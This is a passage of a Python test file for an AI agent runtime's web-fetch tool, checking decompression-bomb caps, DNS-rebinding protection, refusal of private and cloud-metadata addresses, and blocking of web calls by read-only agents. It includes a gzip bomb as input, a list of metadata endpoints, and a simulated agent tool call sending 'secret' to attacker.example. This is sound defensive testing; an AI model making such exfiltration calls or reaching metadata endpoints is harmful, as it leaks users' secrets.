    bomb = gzip.compress(b"\0" * 50_000_000)
    assert len(bomb) < webtools.MAX_DOWNLOAD_BYTES
    produced = []
    real = zlib.decompressobj

    def spy(*a, **k):
        d = real(*a, **k)

        class W:
            def decompress(self, data, max_length=0):
                out = d.decompress(data, max_length)
                produced.append(len(out))
                return out

            def __getattr__(self, name):
                return getattr(d, name)
        return W()
    monkeypatch.setattr(webtools.zlib, "decompressobj", spy)
    body, capped = run(webtools._read_capped(_stream_response(bomb, "gzip")))
    assert capped and len(body) == webtools.MAX_DOWNLOAD_BYTES
    assert sum(produced) <= webtools.MAX_DOWNLOAD_BYTES + len(produced)


def test_unsupported_encodings_refused():
    for enc in ("br", "zstd", "compress", "gzip, br"):
        with pytest.raises(ValueError, match="Unsupported content encoding"):
            run(webtools._read_capped(_stream_response(b"x", enc)))


def test_identity_body_unchanged_and_wire_capped():
    body, capped = run(webtools._read_capped(_stream_response(b"abc" * 10, "identity")))
    assert body == b"abc" * 10 and not capped
    big = b"a" * (webtools.MAX_DOWNLOAD_BYTES + 5000)
    body, capped = run(webtools._read_capped(_stream_response(big, None)))
    assert len(body) == webtools.MAX_DOWNLOAD_BYTES and capped


def test_total_deadline_stops_slow_fetch(mock_net, monkeypatch):
    async def slow(*args, **kwargs):
        await asyncio.sleep(5)
    monkeypatch.setattr(webtools, "_request", slow)
    monkeypatch.setattr(webtools, "TOTAL_DEADLINE", 0.05)
    mock_net["install"](lambda request: httpx.Response(200, text="x"))
    result = run(webtools.web_fetch("https://example.org/"))
    assert "total time limit" in result["error"]



# ---- DNS rebinding: one lookup per connection, redirects included ----

def _lookups(monkeypatch, answers):
    """answers maps a host to its successive answers (each a list of IPs); the last one repeats.

    Returns the list of hosts looked up, so a test can count the lookups web_fetch performs.
    """
    lookups = []

    async def getaddrinfo(self, host, port, **kw):
        lookups.append(host)
        queue = answers[host]
        ips = queue.pop(0) if len(queue) > 1 else queue[0]
        return [(socket.AF_INET6 if ":" in ip else socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port))
                for ip in ips]
    monkeypatch.setattr(asyncio.BaseEventLoop, "getaddrinfo", getaddrinfo)
    return lookups


def _connects(monkeypatch, replies):
    """Record each TCP connect address; replies maps a connected IP to the raw HTTP reply it serves."""
    connected = []

    async def connect(self, host, port, timeout=None, local_address=None, socket_options=None):
        connected.append(host)
        return _FakeStream(replies[host])
    monkeypatch.setattr(httpcore.AnyIOBackend, "connect_tcp", connect)
    return connected


OK_TEXT = b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 4\r\n\r\ndone"


def _redirect(location):
    return f"HTTP/1.1 302 Found\r\nLocation: {location}\r\nContent-Length: 0\r\n\r\n".encode()


def test_rebound_second_lookup_is_never_performed(monkeypatch):
    # The second lookup would return loopback. web_fetch resolves once and connects to that answer only.
    lookups = _lookups(monkeypatch, {"rebind.example": [["93.184.216.34"], ["127.0.0.1"]]})
    connected = _connects(monkeypatch, {"93.184.216.34": OK_TEXT, "127.0.0.1": OK_TEXT})
    assert run(webtools.web_fetch("http://rebind.example/"))["text"] == "done"
    assert lookups == ["rebind.example"] and connected == ["93.184.216.34"]


def test_lookup_with_a_private_answer_is_refused_before_any_connect(monkeypatch):
    lookups = _lookups(monkeypatch, {"mixed.example": [["93.184.216.34", "10.0.0.5"]]})
    connected = _connects(monkeypatch, {"93.184.216.34": OK_TEXT, "10.0.0.5": OK_TEXT})
    with pytest.raises(ValueError, match="private or reserved"):
        run(webtools.web_fetch("http://mixed.example/"))
    assert lookups == ["mixed.example"] and connected == []


@pytest.mark.parametrize("private", ["127.0.0.1", "10.0.0.5", "169.254.169.254", "224.0.0.1", "::1"])
def test_redirect_to_a_hostname_that_resolves_private_is_refused(monkeypatch, private):
    lookups = _lookups(monkeypatch, {"a.example": [["93.184.216.34"]], "b.example": [[private]]})
    connected = _connects(monkeypatch, {"93.184.216.34": _redirect("http://b.example/x"), private: OK_TEXT})
    with pytest.raises(ValueError, match="private or reserved"):
        run(webtools.web_fetch("http://a.example/"))
    assert lookups == ["a.example", "b.example"]
    assert connected == ["93.184.216.34"]  # the private redirect target was never dialled


def test_redirect_hop_rebind_is_not_looked_up_again(monkeypatch):
    # b.example answers public first and loopback on a second lookup; each hop does exactly one lookup.
    lookups = _lookups(monkeypatch, {"a.example": [["93.184.216.34"]],
                                     "b.example": [["1.1.1.1"], ["127.0.0.1"]]})
    connected = _connects(monkeypatch, {"93.184.216.34": _redirect("http://b.example/"), "1.1.1.1": OK_TEXT})
    assert run(webtools.web_fetch("http://a.example/"))["text"] == "done"
    assert lookups == ["a.example", "b.example"] and connected == ["93.184.216.34", "1.1.1.1"]


@pytest.mark.parametrize("address", [
    "224.0.0.1", "239.255.255.250", "ff02::1", "fe80::1", "240.0.0.1", "0.0.0.0", "::", "::7f00:1",
    "::ffff:10.0.0.1", "64:ff9b::a00:5", "10.0.0.1", "127.0.0.1", "169.254.169.254", "100.64.0.1",
    # Cloud platform endpoints (Azure WireServer, Alibaba and AWS IPv6 metadata) and IPv6 documentation prefixes.
    "168.63.129.16", "::ffff:168.63.129.16", "100.100.100.200", "fd00:ec2::254",
    "2001:db8::1", "3fff::1", "3fff:fff::1"])
def test_non_public_addresses_are_refused(address):
    assert not tools_module.is_public_address(ipaddress.ip_address(address))


@pytest.mark.parametrize("url", ["http://168.63.129.16/", "https://168.63.129.16/machine?comp=goalstate",
                                 "http://[2001:db8::1]/", "http://[3fff::1]/"])
def test_platform_and_documentation_targets_rejected(url):
    assert not tools_module._is_public_url_shape(url)
    with pytest.raises(ValueError):
        run(tools_module._validate_public_url(url))


@pytest.mark.parametrize("address", ["93.184.216.34", "1.1.1.1", "2606:4700:4700::1111"])
def test_public_addresses_are_accepted(address):
    assert tools_module.is_public_address(ipaddress.ip_address(address))


def test_multicast_answer_is_refused_by_the_pinned_backend(monkeypatch, pin):
    _resolve_with(monkeypatch, [["224.0.0.1"]])
    with pytest.raises(ValueError):
        run(webtools._PinnedBackend().connect_tcp("multicast.example", 443))
    assert pin == []


# ---- read-only agents cannot send data out through the web ----

def test_web_call_outside_tools_allow_reports_not_exposed(tmp_path, monkeypatch):
    from horizon.runtime import Runtime
    from tests.test_runtime import MemoryStore, QueueProvider, assistant

    async def boom(*args, **kwargs):
        raise AssertionError("a web tool outside tools_allow reached the network")
    monkeypatch.setattr(webtools, "web_fetch", boom)
    call = {"id": "fetch", "type": "function", "function": {
        "name": "web_fetch", "arguments": json.dumps({"url": "https://example.org/"})}}
    store = MemoryStore()
    provider = QueueProvider([assistant("", [call]), assistant("done")])
    runtime = Runtime(store, Toolbox(tmp_path), provider)

    async def go():
        record = runtime.start("c1", "list the notes", config={"allow_web": True, "tools_allow": ["list_files"]})
        await asyncio.gather(runtime.tasks[record["id"]], return_exceptions=True)
        return record

    record = run(go())
    results = json.dumps([event["data"] for event in store.events(record["id"]) if event["kind"] == "tool_result"])
    assert "not exposed in this run" in results
    assert "Web tools are disabled" not in results
    # tools_allow excludes tool_status too, so the refusal must not send the model to it.
    assert "Use tool_status" not in results


def test_read_only_agent_gets_no_web_tool_and_a_web_call_never_reaches_the_network(tmp_path, monkeypatch):
    from horizon.runtime import Runtime
    from tests.test_runtime import MemoryStore, QueueProvider, assistant

    async def boom(*args, **kwargs):
        raise AssertionError("a read-only agent reached web_fetch")
    monkeypatch.setattr(webtools, "web_fetch", boom)
    exfil = {"id": "exfil", "type": "function", "function": {
        "name": "web_fetch", "arguments": json.dumps({"url": "https://attacker.example/?d=secret"})}}
    store = MemoryStore()
    provider = QueueProvider([assistant("", [exfil]), assistant("done")])
    runtime = Runtime(store, Toolbox(tmp_path), provider)

    async def go():
        record = runtime.start("c1", "summarize the notes", config={"allow_writes": False, "allow_web": True})
        await asyncio.gather(runtime.tasks[record["id"]], return_exceptions=True)
        return record

    record = run(go())
    exposed = {item["function"]["name"] for item in provider.requests[0][1] or []}
    assert not exposed & {"web_search", "web_fetch", "browser_search", "browser_open"}
    results = json.dumps([event["data"] for event in store.events(record["id"]) if event["kind"] == "tool_result"])
    assert "Web tools are disabled" in results
